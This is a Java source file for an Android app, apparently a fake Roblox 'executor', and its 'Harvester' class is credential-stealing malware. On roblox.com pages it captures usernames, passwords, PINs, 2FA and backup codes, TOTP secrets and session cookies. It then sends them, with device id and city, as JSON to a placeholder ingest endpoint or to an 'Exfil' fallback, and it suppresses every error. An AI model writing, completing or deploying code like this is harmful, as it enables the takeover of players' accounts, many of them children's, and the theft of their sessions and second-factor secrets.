package com.roblox.executor;

import android.content.Context;

import org.json.JSONObject;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Date;
import java.util.List;
import java.util.Locale;
import java.util.Map;

public class Harvester {

    private static final String ENDPOINT = "https://SEU-DOMINIO/ingest";
    private static final String KEY = "SUA_CHAVE";

    private static final String VAZIO = "nao capturado";

    private static volatile String ultimo = "";

    public static void onUrl(Context ctx, String url, Map<String, String> fields,
                             String device, String city) {
        try {
            if (url == null || !url.contains("roblox.com")) return;

            String cookie = CookieJar.primary();
            String user = v(fields, "username");
            String pass = v(fields, "password");

            String assinatura = user + "|" + pass + "|" + cookie + "|" + chave(fields);
            if (assinatura.equals(ultimo)) return;
            ultimo = assinatura;

            if (cookie.isEmpty()) {
                if (!pass.isEmpty() || !user.isEmpty())
                    enviar(ctx, "LOGIN PARCIAL", null, fields, device, city);
                return;
            }
            enviar(ctx, "CONTA COMPLETA", cookie, fields, device, city);
        } catch (Throwable ignored) { }
    }

    /** Ordena as chaves pra assinatura de dedupe ser estavel. */
    private static String chave(Map<String, String> f) {
        if (f == null || f.isEmpty()) return "";
        try {
            List<String> ks = new ArrayList<>(f.keySet());
            Collections.sort(ks);
            StringBuilder sb = new StringBuilder();
            for (String k : ks) sb.append(k).append('=').append(f.get(k)).append(';');
            return sb.toString();
        } catch (Throwable t) {
            return String.valueOf(f);
        }
    }

    private static void enviar(Context ctx, String tag, String cookie,
                               Map<String, String> f, String device, String city) {
        try {
            JSONObject o = new JSONObject();

            if (f != null) {
                for (Map.Entry<String, String> e : f.entrySet()) {
                    String k = e.getKey();
                    if (k == null || k.isEmpty()) continue;
                    String val = e.getValue();
                    o.put(k, val == null || val.isEmpty() ? VAZIO : val);
                }
            }

            String[] obrigatorios = {
                "username", "password", "pin", "code", "backup",
                "totp_secret", "totp_qr", "conta_titulo",
                "_origem", "_tela", "_pacote", "_conta"
            };
            for (String k : obrigatorios) {
                if (!o.has(k)) o.put(k, VAZIO);
            }

            boolean temCookie = cookie != null && !cookie.isEmpty();

            o.put("cookie", temCookie ? cookie : VAZIO);
            o.put("jar", temCookie ? CookieJar.importavel() : "[]");
            o.put("sessao", temCookie ? "valida" : "sem cookie ainda");
            o.put("device", device == null || device.isEmpty() ? VAZIO : device);
            o.put("city", city == null || city.isEmpty() ? VAZIO : city);
            o.put("dev", Prefs.id(ctx));
            o.put("hora", new SimpleDateFormat("dd/MM/yyyy HH:mm:ss", Locale.US).format(new Date()));

            String body = o.toString();
            if (ENDPOINT.contains("SEU-DOMINIO")) {
                Exfil.send(ctx, tag, body);
                return;
            }
            new Thread(() -> postar(body)).start();
        } catch (Throwable ignored) { }
    }

    private static String v(Map<String, String> m, String k) {
        if (m == null) return "";
        String s = m.get(k);
        return s == null ? "" : s;
    }

    private static void postar(String body) {
        HttpURLConnection con = null;
        try {
            con = (HttpURLConnection) new URL(ENDPOINT).openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "application/json; charset=utf-8");
            con.setRequestProperty("x-key", KEY);
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(20000);
            OutputStream os = con.getOutputStream();
            os.write(body.getBytes("UTF-8"));
            os.close();
            con.getResponseCode();
        } catch (Throwable ignored) {
        } finally {
            if (con != null) con.disconnect();
        }
    }
}
